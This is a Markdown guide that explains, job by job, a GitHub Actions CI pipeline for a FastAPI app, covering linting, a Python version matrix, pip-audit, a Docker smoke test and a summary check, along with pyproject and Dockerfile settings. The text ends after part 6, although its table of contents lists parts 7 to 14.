# GitHub Actions CI for FastAPI, from first principles

> **Goal.** By the end you should be able to:
> 1. explain *why* every line of [`.github/workflows/ci.yml`](.github/workflows/ci.yml) exists,
> 2. calmly debug a red build, and
> 3. design a pipeline like this one for a brand-new project on your own.
>
> Keep `ci.yml` open next to this guide. Everything here refers to real, working files in this folder.

**Map of this guide**

| Part | What you learn |
|---|---|
| [1. Why CI exists](#part-1-why-ci-exists) | The problem CI solves, and what makes a pipeline *good* |
| [2. How GitHub Actions works](#part-2-how-github-actions-works) | The mental model: events, workflows, jobs, steps, runners |
| [3. The project under test](#part-3-the-project-under-test) | The FastAPI app, lockfiles, and the golden rule of CI |
| [4. Designing the pipeline](#part-4-designing-the-pipeline-why-before-what) | How a senior engineer decides *what* to check and in *what order* |
| [5. ci.yml line by line](#part-5-ciyml-walkthrough) | Every block explained |
| [6. Supporting files](#part-6-supporting-files) | pyproject config, test isolation, Dockerfile, Dependabot |
| [7. Security](#part-7-security-best-practices) | SHA pinning, least privilege, script injection |
| [8. Speed](#part-8-speed-best-practices) and [9. Reliability](#part-9-reliability-best-practices) | Making it fast and trustworthy |
| [10. Put it on GitHub](#part-10-putting-it-on-github-step-by-step) | Push, protect `main`, open your first PR |
| [11. Debugging](#part-11-debugging-a-red-build) | A repeatable process and a table of common failures |
| [12. Exercises](#part-12-exercises-break-it-on-purpose) | Break the pipeline on purpose and learn from it |
| [13. Next steps](#part-13-where-to-go-next) | CD, databases, image scanning |
| [14. Self-check](#part-14-self-check-can-you-explain-these) | Interview-style questions with answers |

---

## Part 1: Why CI exists

### 1.1 The problem

Picture five engineers working on a FastAPI service with no CI:

- **Asha** adds an endpoint. It works on her laptop, which runs Python 3.14. Production runs 3.12, and she used a feature that doesn't exist there.
- **Ben** renames a function. **Chen's** branch, written last week, still calls the old name. Each branch works *alone*, but after both are merged, `main` is broken.
- **Dev** installed a package by hand months ago and forgot to add it to `pyproject.toml`. Everything works for Dev, but on a fresh machine the import fails.
- Nobody ran the tests on Friday's "tiny change".
- A **customer** finds the bug in production.

The root causes are not "bad engineers". They're structural:

1. **Humans forget.** Running five commands before every push is exactly the kind of task humans skip.
2. **Every laptop is different**: the OS, the Python version, the packages installed, environment variables, leftover files.
3. **Changes interact.** Two correct changes can be incorrect together.
4. **Bugs get more expensive the later you find them:**

```
found in your editor     →  seconds to fix
found by CI on your PR   →  minutes
found in code review     →  hours (someone else's time too)
found in production      →  days, money, customer trust
```

### 1.2 The idea

> **Continuous Integration (CI):** every change is automatically checked, in a clean and identical environment, *before* it is allowed into the main branch.

Each phrase in that sentence does work:

- **Continuous**: on *every* push, not once a week.
- **Integration**: everyone merges small changes into `main` often, instead of huge ones rarely.
- **Automatically**: machines don't forget, don't get tired, and don't skip steps on Friday.
- **Clean, identical environment**: a fresh machine that is *not* your laptop, every time.
- **Before it is allowed**: CI is a *gate*. It turns "I think it works" into "it provably passes these checks".

**Analogy:** a pilot's pre-flight checklist. Experienced pilots still run it before every flight. That isn't because they're bad pilots: humans are inconsistent, and checklists aren't. CI is the checklist your code goes through every time.

### 1.3 What CI is *not*

- **Not CD.** CI answers *"is this change good?"* Continuous Delivery or Deployment (CD) answers *"ship it"*. This guide is about CI; [Part 13](#part-13-where-to-go-next) points you to CD.
- **Not a replacement for running checks locally.** CI is the safety net, not the first line of defence. You should run the same commands on your laptop first, which is fast, and let CI provide the guarantee.
- **Not a replacement for code review.** CI checks what machines can check: does it work, is it formatted, are the types right, are there known vulnerabilities. Humans check design, naming, and "is this the right thing to build?"

### 1.4 What makes a pipeline *good*

A good pipeline has three properties:

1. **Trustworthy.** Green really means OK; red really means broken. A *flaky* pipeline, one that sometimes goes red for no reason, is worse than no pipeline, because people learn to ignore red and click "Re-run".
2. **Fast.** Feedback should arrive in minutes. If CI takes 40 minutes, people batch up changes and switch context. This pipeline takes about 2 to 4 minutes.
3. **Reproducible.** The same commit should give the same result today and in six months. Lockfiles and pinned versions are what make that possible.

> Every best practice in this guide serves one of those three. When you're unsure about a choice, ask:
> *"Does this make the pipeline more trustworthy, faster, or more reproducible?"*

---

## Part 2: How GitHub Actions works

### 2.1 The mental model

```
 something happens      GitHub finds the          …starts a fresh         …which runs its
 in your repository     matching workflow         machine for each job    steps in order
 ──────────────────     ─────────────────         ────────────────────    ───────────────
   EVENT          ──►     WORKFLOW          ──►     JOB (on a RUNNER) ──►   STEP
   push                   .github/workflows/        quality                 "uv run pytest"
   pull_request           ci.yml                    test                    "uses: actions/checkout"
   schedule                                         docker …
```

In plain words, a workflow says:

> *"When **X** happens, get a **fresh machine**, run **these commands**, and tell me if **any of them failed**."*

### 2.2 Vocabulary

| Term | Simple meaning | In our `ci.yml` |
|---|---|---|
| **Workflow** | One YAML file in `.github/workflows/`. One automated process. | `ci.yml`, named `CI` |
| **Event / trigger** | What starts the workflow | `push`, `pull_request`, `schedule`, `workflow_dispatch` |
| **Job** | A group of steps that runs on **one machine**. Jobs run **in parallel** unless linked with `needs:`. | `quality`, `test`, `audit`, `docker`, `ci-success` |
| **Step** | One command (`run:`) or one action (`uses:`) inside a job. Steps run **in order**. | "Run tests with coverage" |
| **Action** | A reusable, pre-packaged step someone published, like a library function | `actions/checkout`, `astral-sh/setup-uv` |
| **Runner** | The machine that runs a job. GitHub-hosted runners are fresh virtual machines (VMs). | `ubuntu-24.04` |
| **Matrix** | Run the same job several times with different values | Python 3.12 / 3.13 / 3.14 / 3.15 |
| **Artifact** | Files saved from a run, to download later or hand to another job | `coverage.xml`, `junit.xml` |
| **Cache** | Files saved *between* runs, purely to go faster | uv's package cache, Docker layers |
| **Status check** | The ✅ / ❌ GitHub shows on a commit or PR for each job | "CI passed" |
| **`GITHUB_TOKEN`** | A temporary password GitHub creates for each run; it expires when the run ends | Limited by `permissions:` |

### 2.3 What a runner really is, and its four consequences

When a job starts, GitHub gives it a **brand-new virtual machine** (Ubuntu, with common tools such as git, curl and Docker pre-installed). When the job ends, the VM is **destroyed**. Nothing survives.

That one fact explains half of the YAML:

1. **Your code isn't there**, so the first step of every job is `actions/checkout`.
2. **Your dependencies aren't there**, so every run must install them. That's slow, which is why we **cache**.
3. **Jobs can't see each other's files**, because they're on different machines. To keep or pass files you use **artifacts**.
4. **Nothing from your laptop is there**: no `.env`, no globally installed packages, not whatever Python you happen to have. Everything the project needs must be **declared in the repo**. That's exactly why CI catches "works on my machine" bugs: the runner is the ultimate *someone else's machine*.

### 2.4 Order: steps vs jobs

- **Steps** inside a job run **top to bottom** on the **same machine** and share files. If a step fails, the remaining steps are **skipped** (unless they have an `if:` condition) and the job fails.
- **Jobs** run **in parallel** on **different machines** by default. `needs: [a, b]` means *"wait until `a` and `b` have succeeded"*. If a needed job fails, this job is **skipped**.

Here's what our pipeline looks like over time:

```
time ──────────────────────────────────────────────────────────────►
quality      ███                          ┐
test 3.12    ██████                       │
test 3.13    ██████                       │ all start at the same time
test 3.14    ██████                       │ (parallel jobs)
test 3.15    ██████                       │
audit        ██                           ┘
docker              ████████              ← waits for quality + every test job (needs:)
ci-success                  █             ← waits for everything, gives the verdict
```

Total time ≈ the *longest path*, not the sum of all jobs.

### 2.5 Exit codes: the one idea everything rests on

Every program, when it finishes, hands back a number to whoever started it:

- **`0`** means success.
- **anything else** means failure.

`pytest` returns `1` if any test failed. `ruff` returns `1` if it found problems. `mypy` returns `1` on type errors. `pytest-cov` makes pytest return non-zero when coverage is below the threshold. `test "$uid" != "0"` returns `1` if the container runs as root.

**GitHub Actions doesn't understand Python, tests, or coverage.** It looks at only one thing: the exit code of each step.

```
non-zero exit code → step ❌ → job ❌ → status check ❌ → PR merge blocked
```

Try it yourself:

```powershell
uv run pytest; $LASTEXITCODE      # PowerShell: prints 0 when tests pass
```

```bash
uv run pytest; echo $?            # bash
```

> **Key insight:** "adding a check to CI" really means *"find a command that exits non-zero when the thing I care about is wrong"*. Once you see that, you can add any check you like.

### 2.6 Expressions: `${{ ... }}`

Text inside `${{ }}` is evaluated **by GitHub, before the step runs**, and the result is **pasted into the text**.

```yaml
name: Test (Python ${{ matrix.python-version }})
# GitHub turns this into: "Test (Python 3.12)", "Test (Python 3.13)", …
```

The main **contexts** you'll use:

| Context | Contains | Example |
|---|---|---|
| `github` | Information about the event and repo | `github.ref`, `github.event_name` |
| `env` | Variables from `env:` blocks | `env.UV_VERSION` |
| `matrix` | This job's matrix values | `matrix.python-version` |
| `needs` | Results and outputs of jobs listed in `needs:` | `needs.*.result` |
| `secrets` | Encrypted secrets you configured | `secrets.DEPLOY_KEY` |

The status functions are `success()`, `failure()`, `always()` and `cancelled()`; the utilities include `join()` and `contains()`.

> ⚠️ Because the result is *pasted as text*, putting `${{ }}` **inside a `run:` script** can let attackers inject commands. See [7.4](#74-never-put-expressions-inside-run-script-injection).

---

## Part 3: The project under test

```
CI/
├── .github/
│   ├── workflows/ci.yml   ← the pipeline (what this guide is about)
│   └── dependabot.yml     ← bot that opens PRs to update dependencies and action versions
├── app/
│   ├── main.py            ← FastAPI app: /health and /items create/read/delete routes
│   ├── models.py          ← Pydantic schemas: validates every request
│   └── store.py           ← in-memory storage behind a small class
├── tests/
│   ├── conftest.py        ← fixtures: a fresh, empty store for every test
│   ├── test_health.py
│   └── test_items.py      ← includes 7 parametrized "bad input" cases
├── pyproject.toml         ← dependencies + ALL tool configuration
├── uv.lock                ← exact version + hash of all 39 packages (commit this!)
├── .python-version        ← default Python for local development (3.14)
├── Dockerfile             ← production image: multi-stage, non-root
├── .dockerignore / .gitignore
├── README.md
└── CI_GUIDE.md            ← you are here
```

### 3.1 Why a lockfile? (reproducibility)

`pyproject.toml` says `fastapi>=0.168.0`. That's a **range**: "0.168 or anything newer". Install today and you might get 0.168.0; next month you might get 0.170.0, which could behave differently. FastAPI itself depends on Starlette and Pydantic (*transitive dependencies*), and each of those has ranges too.

`uv.lock` records the **exact version of every package** (all 39, including transitive ones) plus a **hash**, a fingerprint, of each file.

> **Analogy:** `pyproject.toml` is the *recipe* ("some flour, about two eggs"). `uv.lock` is the *receipt*: exactly which brand and batch were bought. CI installs from the receipt, so CI tests exactly what you tested, and the Docker image ships exactly what CI tested.

The hashes are also a **security** feature: if a package file were tampered with, its hash wouldn't match and the install would fail.

**`uv sync --locked`** means:
1. install *exactly* what's in `uv.lock`, **and**
2. **fail** if `uv.lock` is out of date with `pyproject.toml`. That catches "I added a dependency but forgot to commit the updated lockfile".

> **Why uv instead of pip?** pip with a `requirements.txt` works too. uv does the same jobs (install Python, create the virtualenv, resolve, lock, install) with one tool, and far faster. In CI, speed means both money and feedback time. The *concepts* (locking, pinning, caching) carry over to any tool.

### 3.2 The golden rule: CI is a thin layer over commands you can run locally

Look at the `run:` lines in `ci.yml`: `uv run ruff check .`, `uv run mypy`, `uv run pytest`. **None of the rules live in the YAML.** Which lint rules apply, how strict mypy is, and the coverage threshold are all in `pyproject.toml`.

Why that matters:

- You can **reproduce any CI failure on your laptop** with the exact same command.
- You never debug "CI-only behaviour" by pushing 15 commits called `fix ci`.
- Moving to another CI system (GitLab, Jenkins) means rewriting a small YAML file, not your quality rules.

### 3.3 Run it locally first

```bash
uv sync                          # create .venv and install everything from uv.lock
uv run ruff check .              # lint
uv run ruff format --check .     # formatting
uv run mypy                      # types
uv run pytest                    # tests + coverage gate
uv run uvicorn app.main:app --reload   # then open http://127.0.0.1:8000/docs
```

All of these pass right now: 17 tests, 98% coverage. Make it a habit to run them before every push.

---

## Part 4: Designing the pipeline (why before what)

A senior engineer doesn't start from YAML. They start from **risks**: *"What could go wrong with a change, and what's the cheapest check that catches it?"*

| Risk | Check | Job | Cost |
|---|---|---|---|
| Inconsistent style, unused imports, likely bugs, security smells | `ruff check`, `ruff format --check` | `quality` | seconds |
| Wrong types (a `str` where an `int` is expected, unhandled `None`) | `mypy --strict` | `quality` | seconds |
| Wrong behaviour (wrong status code, wrong data) | `pytest` | `test` | seconds |
| Works on 3.14 but breaks on 3.12 | test **matrix** | `test` | free (runs in parallel) |
| New code merged without tests | coverage ≥ 90% | `test` | free (comes with the tests) |
| A dependency has a known security hole | `pip-audit` | `audit` | seconds |
| Image doesn't build, app doesn't start in the container, image runs as root | Docker build + smoke test | `docker` | 1–2 minutes |
| Lockfile out of date with `pyproject.toml` | `uv sync --locked` | every job | free |

**Design principles:**

1. **Cheap checks first.** Static checks take seconds. There's no point waiting two minutes for Docker to discover a typo.
2. **Parallelise what's independent.** `quality`, `test` and `audit` don't depend on each other, so they run at the same time.
3. **Sequence what's dependent.** `docker` needs `quality` and `test`: building an image from code already known to be broken wastes time and muddies the signal.
4. **Give one clear verdict.** `ci-success` summarises everything into a single check.

```
   ┌──────────────┐
   │ quality      │──┐
   └──────────────┘  │   ┌──────────────┐
   ┌──────────────┐  ├──►│ docker       │──┐
   │ test (x4 py) │──┘   └──────────────┘  │   ┌──────────────┐
   └──────────────┘                        ├──►│ ci-success   │ ◄─ the ONE required check
   ┌──────────────┐                        │   └──────────────┘
   │ audit        │────────────────────────┘
   └──────────────┘
```

---

## Part 5: ci.yml walkthrough

### 5.1 `name`

```yaml
name: CI
```

Shown in the Actions tab and as a prefix on every check, for example "CI / Lint & type-check".

### 5.2 `on`: when does it run?

```yaml
on:
  push:
    branches: [main]
  pull_request:
  schedule:
    - cron: "0 6 * * 1"
  workflow_dispatch:
```

| Trigger | Why |
|---|---|
| `push` to `main` | After a merge, prove `main` is still healthy. Only `main`: if `push` ran on *every* branch, each PR commit would run CI twice (once for the push, once for the PR). |
| `pull_request` | **The gate.** It runs against the PR's *merge result*: GitHub tests what `main` **would look like after merging**, not just your branch. That catches the Ben-and-Chen problem from 1.1. |
| `schedule` | Cron syntax is `minute hour day-of-month month day-of-week`, so `0 6 * * 1` means Mondays at 06:00 **UTC**. Why: new vulnerabilities are published every day. Your code didn't change, but it may have *become* vulnerable. (Scheduled runs use the default branch. GitHub pauses schedules in public repos after 60 days without activity. Try [crontab.guru](https://crontab.guru) to read cron expressions.) |
| `workflow_dispatch` | Adds a **"Run workflow"** button in the Actions tab, for manual runs. |

### 5.3 `permissions`: least privilege

```yaml
permissions:
  contents: read
```

Every run gets a `GITHUB_TOKEN`. What it can do depends on `permissions`. We limit it to **reading** the repo, which is all CI needs to clone the code.

Why it matters: if any action or dependency in this run were malicious, the token it could steal **can't push code, create releases, or change settings**. This is the *principle of least privilege*: grant only what's needed. A job that needs more, such as publishing an image (`packages: write`), asks for it at the job level.

### 5.4 `concurrency`: cancel outdated runs

```yaml
concurrency:
  group: ${{ github.workflow }}-${{ github.event.pull_request.number || github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}
```

- **`group`**: runs with the same group name are "the same lane". For a PR it's `CI-42` (PR number 42); for `main` it's `CI-refs/heads/main`. In an expression, `a || b` means "a if it has a value, otherwise b".
- **`cancel-in-progress`**: when a new run starts in the same lane, cancel the old one, **but only for PRs**.

If you push three commits to a PR within a minute, only the newest result matters, so this gives one run instead of three. On `main` we **never** cancel: every merged commit deserves a complete result, so you can tell exactly which commit broke something.

### 5.5 `env` and `defaults`

```yaml
env:
  UV_VERSION: "0.13.7"
  PIP_AUDIT_VERSION: "2.10.1"
  FORCE_COLOR: "1"

defaults:
  run:
    shell: bash
```

- **Pinned tool versions.** The same uv runs on your laptop, in CI, and in the Dockerfile. A new uv release can't change CI's behaviour overnight; you upgrade **deliberately**.
- **`FORCE_COLOR`**: tools turn colour off when they aren't writing to a terminal. Coloured logs are much easier to read.
- **`shell: bash`**: when you set this explicitly, GitHub runs every script as `bash --noprofile --norc -eo pipefail`:
  - `-e`: stop at the **first** failing command. Without it, a script could fail on line 1 and still "succeed" because line 2 worked.
  - `-o pipefail`: in `cmd1 | cmd2`, a failure of `cmd1` fails the whole line, not just a failure of `cmd2`.

  If you leave `shell` out, GitHub uses `bash -e` *without* `pipefail`.

### 5.6 Job: `quality` (lint and type-check)

```yaml
quality:
  name: Lint & type-check
  runs-on: ubuntu-24.04
  timeout-minutes: 10
  steps:
    - name: Check out code
      uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      with:
        persist-credentials: false
    - name: Install uv (and restore its cache)
      uses: astral-sh/setup-uv@36300bab3f61b84e19f32b6bd26b7897f3c7e951 # v10.4.2
      with:
        version: ${{ env.UV_VERSION }}
        enable-cache: true
    - run: uv sync --locked
    - run: uv run ruff check --output-format=github .
    - run: uv run ruff format --check --diff .
    - run: uv run mypy
```

Line by line:

- **`quality:`** is the job's **ID**, used in `needs:`. **`name:`** is the human label shown in the UI and used as the status-check name.
- **`runs-on: ubuntu-24.04`**, pinned rather than `ubuntu-latest`. `ubuntu-latest` moves to a new Ubuntu release on GitHub's schedule, so your build could break on a day you changed nothing. Pinned, you upgrade when *you* choose; the trade-off is that you must bump it yourself every couple of years. **Why Linux at all?** Production runs on Linux (in Docker), and Linux runners are the cheapest and fastest. Windows and macOS runners cost more per minute.
- **`timeout-minutes: 10`**. The default is **360 minutes (6 hours)**, so a test that hangs waiting on a network call would burn 6 hours of runner time. Set it to about 3–5× the normal duration.
- **`actions/checkout`** clones your repo onto the runner.
  - **`persist-credentials: false`**: by default, checkout saves the `GITHUB_TOKEN` into `.git/config` so later steps can `git push`. We never push, so don't leave a credential on disk where any later step, or a malicious dependency, could read it.
  - The long hex string is a **commit SHA** pin. See [7.1](#71-pin-actions-to-a-full-commit-sha).
- **`astral-sh/setup-uv`** installs uv at our pinned version. **`enable-cache: true`** restores uv's package cache from earlier runs. The cache **key** is built from the OS, the Python version and a **hash of `uv.lock`**. If `uv.lock` hasn't changed, packages come from the cache in seconds instead of from PyPI; if it has changed, the key changes and a fresh cache is built.
  > This is the rule for *every* cache: **key it on whatever determines its contents.**
- **`uv sync --locked`**: install exactly what's in the lockfile, or fail if the lockfile is stale ([3.1](#31-why-a-lockfile-reproducibility)).
- **`ruff check --output-format=github`**: this output format makes GitHub show each error as an **annotation**, inline on the exact line in the PR's "Files changed" tab.
- **`ruff format --check --diff`**: `--check` means "don't change files; exit `1` if anything *would* change", and `--diff` shows what. You fix it locally with `uv run ruff format .`. Enforcing formatting in CI ends style debates in code review, and keeps diffs down to real changes.
- **`mypy`** reads its settings (`strict`, `files`) from `pyproject.toml`. **Why types matter for FastAPI:** FastAPI already uses your type hints to validate requests, and mypy checks that *your own code* uses them consistently. For example, `store.get()` returns `Item | None`, so mypy **forces** `get_item` to handle `None`, which is why the 404 check exists. A whole class of crash (`AttributeError: 'NoneType' object has no attribute …`) is caught without running anything.

### 5.7 Job: `test` (the matrix)

```yaml
test:
  name: Test (Python ${{ matrix.python-version }})
  strategy:
    fail-fast: false
    matrix:
      python-version: ["3.12", "3.13", "3.14", "3.15"]
  steps:
    # checkout + setup-uv (with python-version: ${{ matrix.python-version }})
    - run: uv sync --locked
    - run: uv run pytest --cov-report=term-missing --cov-report=xml --junitxml=junit.xml
    - name: Upload test and coverage reports
      if: ${{ !cancelled() }}
      uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2
      with:
        name: test-reports-py${{ matrix.python-version }}
        path: |
          coverage.xml
          junit.xml
        retention-days: 14
```

**The matrix.** GitHub makes **four copies** of this job, one per Python version, and runs them in parallel. Inside each copy, `${{ matrix.python-version }}` is that copy's value.

**Why these versions?** `pyproject.toml` says `requires-python = ">=3.12"`. That's a **promise** to everyone who uses this code. Test the **oldest** version you promise (3.12), the **newest** that exists (3.15), and the ones in between:

- the oldest catches *"I used a feature that's too new"*;
- the newest catches *"something I rely on was deprecated and has now been removed"*.

**`fail-fast: false`**. The default (`true`) cancels the other copies as soon as one fails. With `false`, you see the full picture: *"fails only on 3.12"* and *"fails everywhere"* lead to very different diagnoses.

**`python-version:` on setup-uv** sets `UV_PYTHON`, and uv downloads that Python if the runner doesn't have it.

**The pytest command.** `--cov` is already in `addopts` in `pyproject.toml`. The command line adds:
- `--cov-report=term-missing`: a coverage table in the log, with the line numbers that aren't tested;
- `--cov-report=xml`: `coverage.xml`, for tools such as Codecov or SonarQube;
- `--junitxml=junit.xml`: the standard test-results format that many tools can display.

**The coverage gate.** `fail_under = 90` in `pyproject.toml` makes pytest fail below 90%. Coverage is the percentage of lines, and with `branch = true` also of `if`/`else` branches, that the tests execute.

> **Senior nuance:** coverage tells you what is *definitely not* tested. High coverage does **not** prove the tests are good. Treat 90% as a floor that stops regressions, not a target to game. Never write tests without assertions just to hit a number.

**`if: ${{ !cancelled() }}`**. By default a step only runs if every earlier step succeeded. So when tests *fail*, which is exactly when you want the reports, the upload would be skipped. The status functions:

| Condition | The step runs when… |
|---|---|
| *(none)*, the same as `success()` | everything before it succeeded |
| `failure()` | something before it failed |
| `always()` | always, **even if the run was cancelled** |
| `!cancelled()` | always, **except** when the run was cancelled (usually what you want) |

**Unique artifact names.** All four matrix copies upload artifacts, and names must be unique within a run, which is why the name includes `py${{ matrix.python-version }}`.

**`retention-days: 14`**. The default is 90 days. Two-week-old test reports are rarely useful, and they count against your storage.

### 5.8 Job: `audit` (known vulnerabilities)

```yaml
- name: Export the exact locked versions (with hashes)
  run: >-
    uv export --locked --no-emit-project
    --format requirements.txt --output-file requirements-audit.txt
- name: Scan for known vulnerabilities (pip-audit)
  run: >-
    uvx "pip-audit@${PIP_AUDIT_VERSION}"
    --strict --disable-pip --require-hashes
    --requirement requirements-audit.txt
```

**What's being checked?** A **CVE** (or GHSA / PYSEC advisory) is a *publicly known* vulnerability with an ID. Public databases such as [OSV](https://osv.dev) map *package + version* to *known vulnerabilities*. pip-audit compares your exact locked versions against them.

- **Step 1** exports every package in `uv.lock`, with exact versions and hashes. That includes dev tools: they run in CI with access to your code, so they're part of your *supply chain* too.
- **Step 2** runs pip-audit with these flags:
  - `--strict`: fail if any package *can't* be audited, instead of silently skipping it;
  - `--disable-pip --require-hashes`: don't resolve or install anything; audit exactly the hashed list (faster, and exactly what's locked);
  - `uvx` runs a tool in a temporary, isolated environment without adding it to your project. `tool@version` pins it.
- **`>-`** is YAML for "join these lines with spaces". It's one long command split for readability.

**When it fails:**
1. Read the advisory. Does it affect how you use the package?
2. Usually you upgrade: `uv lock --upgrade-package <name>`, then commit `uv.lock`.
3. If there's no fix yet and you've judged it doesn't affect you, add `--ignore-vuln <ID>` **with a comment explaining why and a date to revisit**. Never just delete the job.

**Trade-off:** a blocking audit means a newly published CVE in some dev tool can turn *unrelated* PRs red. Some teams make it non-blocking on PRs and blocking only on the schedule. For most services, blocking is the right default, because it forces the issue to be handled.

> **A real decision from building this project:** uv has a built-in `uv audit` command, and it's simpler. But when run here it printed *"`uv audit` is experimental and may change without warning."*
> **Senior rule: don't put experimental tools on the critical path of a required check.** We used pip-audit, the stable tool maintained by the Python Packaging Authority (PyPA). Revisit `uv audit` when it's stable.

### 5.9 Job: `docker` (build and smoke test)

**Why does this job exist if the tests already pass?** The tests use FastAPI's `TestClient`, which runs the app *inside the pytest process*. They prove the **code** works. They do **not** prove the **thing you ship**, the container image, works. Problems tests can't see:

- the Dockerfile's `COPY` misses a folder;
- a package used at runtime is only in the *dev* dependency group, so it isn't in the image;
- a typo in `CMD` (`app.mian:app`);
- the server binds to `127.0.0.1` instead of `0.0.0.0`, so nothing outside the container can reach it;
- the image runs as **root**.

```yaml
docker:
  needs: [quality, test]
  steps:
    # checkout …
    - uses: docker/setup-buildx-action@f87e5991a6d7451dcb8d9637bfbc97413f497069 # v4.4.1
    - uses: docker/build-push-action@c3c9e263c25d99ce0380d002d59b67737d91b0dc # v7.4.0
      with:
        context: .
        push: false
        load: true
        tags: items-api:ci
        cache-from: type=gha
        cache-to: type=gha,mode=max
```

- **`needs: [quality, test]`**: build only once the code is known to be good.
- **Buildx** is Docker's modern builder (BuildKit). It's required for the GitHub Actions cache backend.
- **`push: false`**: CI *verifies*. *Publishing* is a separate, deliberate step (CD) that needs write permissions we don't grant here.
- **`load: true`**: Buildx builds inside its own container, and `load` copies the finished image into the runner's normal Docker so that `docker run` can use it.
- **`cache-from/to: type=gha`** stores image layers in the GitHub Actions cache. `mode=max` caches the *builder stage's* layers too, so the expensive "install dependencies" layer is reused whenever `uv.lock` hasn't changed.

```yaml
- name: Verify the container does not run as root
  run: |
    uid="$(docker run --rm --entrypoint id items-api:ci -u)"
    echo "Container runs as UID $uid"
    test "$uid" != "0"
```

This is **a policy turned into a test**. `id -u` prints the user ID, and `0` is root. If someone deletes `USER app` from the Dockerfile, CI fails. Rules that are enforced by a machine don't get forgotten.

```yaml
- name: Start the container and wait for /health
  run: |
    docker run --detach --name api --publish 8000:8000 items-api:ci
    for attempt in $(seq 1 30); do
      if curl --fail --silent --show-error http://localhost:8000/health; then
        echo "API healthy after $attempt attempt(s)"; exit 0
      fi
      sleep 1
    done
    echo "::error title=Smoke test failed::API did not become healthy within 30s"
    exit 1
```

- **Why a polling loop instead of `sleep 10`?** A fixed sleep is either too long (slow) or too short (**flaky**). *Poll until ready, with a deadline* is the standard pattern.
- **`curl --fail`** exits non-zero on HTTP errors (status ≥ 400). Without it, curl "succeeds" on a 500 error.
- **`::error title=…::message`** is a *workflow command*: GitHub shows it as a red annotation at the top of the run summary.

The next step, **"Exercise a real endpoint"**, POSTs an item and then GETs it back. That proves routing, validation and JSON serialisation work in the **real server** (uvicorn), not just in `TestClient`.

The **"Show container logs"** step has `if: ${{ always() }}`, because you need the logs most when something failed. `|| true` makes sure the log step itself never fails, for example if the container never started.

### 5.10 Job: `ci-success` (one check to rule them all)

```yaml
ci-success:
  name: CI passed
  if: ${{ always() }}
  needs: [quality, test, audit, docker]
  steps:
    - name: Check that every job succeeded
      env:
        RESULTS: ${{ join(needs.*.result, ' ') }}
      run: |
        for result in $RESULTS; do
          if [ "$result" != "success" ]; then
            echo "::error title=CI failed::At least one job ended with '$result'"; exit 1
          fi
        done
```

**The problem it solves.** Branch protection asks you to list the *names* of required checks. The matrix creates "Test (Python 3.12)", "Test (Python 3.13)" and so on. If you add 3.16 next year, you must remember to update the settings by hand; forget, and 3.16 failures won't block merges.

**The bigger trap:** GitHub treats a **skipped** required check as **passing**. Without `if: always()`, a failure upstream would cause this job to be *skipped*, which GitHub would count as green.

**The solution:** a single job that needs everything, always runs, and fails unless **every** result is `success`.

- `needs.*.result` is the list of results of all needed jobs. Each one is `success`, `failure`, `cancelled` or `skipped`.
- `join(…, ' ')` turns that list into text like `"success success failure success"`.
- The value goes in through `env:` and is never pasted into the script. That's the safe pattern from [7.4](#74-never-put-expressions-inside-run-script-injection).

In branch protection you then require **only** `CI passed`.

---

## Part 6: Supporting files

### 6.1 `pyproject.toml`: where the rules live

**Ruff** (linting and formatting) is configured by rule *families*:

| Code | Family | Catches |
|---|---|---|
| `E`, `W` | pycodestyle | Basic style errors |
| `F` | pyflakes | Unused imports, undefined names: **real bugs** |
| `I` | isort | Import ordering |
| `B` | flake8-bugbear | Likely bugs, e.g. mutable default arguments |
| `UP` | pyupgrade | Old syntax that has a modern equivalent |
| `S` | flake8-bandit | Security smells: hard-coded passwords, `eval`, … |
| `SIM`, `N`, `RUF` | simplify, naming, ruff's own | Readability |
| `FAST` | FastAPI | FastAPI-specific mistakes |

`target-version = "py312"` stops ruff from suggesting syntax newer than our oldest supported Python. In `tests/`, `S101` (use of `assert`) is ignored, because `assert` is how pytest works.

**mypy:** `strict = true` turns on every check. `python_version = "3.12"` type-checks against the **oldest** supported Python. It was verified while building this project: mypy flags `from warnings import deprecated`, an API that only exists from 3.13 onwards.

**pytest:**
- `pythonpath = ["."]` lets tests `import app`.
- `--strict-markers` and `--strict-config` turn typos into errors. Without them, a misspelled marker or setting is *silently ignored*, which means a check you believe is on is actually off.
- `xfail_strict = true`: a test marked "expected to fail" that suddenly *passes* is reported, so you notice and remove the marker.
- **`filterwarnings = ["error"]`**: every warning fails the build. **The real story:** while this project was being built, this setting failed the test run. Starlette 1.10 had deprecated using `httpx` with its `TestClient` in favour of `httpx2`.
  - *Without* this setting: a line in the log that nobody reads, until some future Starlette removes support and every test breaks at once, under pressure, tangled up with other upgrades.
  - *With* it: fixed in one minute on the day it appeared (`uv remove --dev httpx`, then `uv add --dev httpx2`).
  - Trade-off: sometimes a third-party library emits a warning you can't fix. Then add a **narrow** ignore, such as `"ignore::DeprecationWarning:some_lib.*"`, with a comment. Make it targeted, never blanket.

**coverage:** `source = ["app"]` measures only your code, not the tests or libraries. `branch = true` counts both sides of each `if`. `show_missing` prints the untested line numbers.

### 6.2 `tests/conftest.py`: test isolation

The app keeps one global `_store`. If tests shared it, `test_list_items_starts_empty` would pass or fail depending on **which tests ran before it**. It might pass when you run one file locally and fail in CI, where everything runs. That's a **flaky test**, the thing that destroys trust in CI.

The `client` fixture uses FastAPI's `app.dependency_overrides` to give each test a brand-new `ItemStore`, then clears the override afterwards. The pattern scales: in a real app you override `get_db` so each test gets a clean test database or a transaction that's rolled back.

`@pytest.mark.parametrize` turns one test function into 7 separate cases, each reported on its own, so you see exactly which bad input wasn't rejected.

### 6.3 `Dockerfile`

| Technique | Why |
|---|---|
| **Multi-stage build** (`builder` → `runtime`) | The final image has no uv, no compilers and no pytest/ruff/mypy. It's smaller, with less for an attacker to use. |
| **Dependencies first, code second** | Docker caches each layer and rebuilds from the first changed layer down. `uv.lock` rarely changes; your code changes every commit. |
| `--mount=type=cache` | uv's download cache persists between builds without ending up in the image. |
| `--mount=type=bind` for `uv.lock`/`pyproject.toml` | The files are available during the step without adding a layer. |
| `uv sync --locked --no-dev` | **The same lockfile CI tested**, minus the dev tools. The image ships exactly the versions that passed. |
| `UV_COMPILE_BYTECODE=1` | Pre-compiles `.pyc` files for faster startup. |
| `UV_PYTHON_DOWNLOADS=never` | Use the image's own Python; never download another. |
| **Non-root `USER app`** | If the app is compromised, the attacker isn't root. Files stay owned by root, so the app can't modify its own code. |
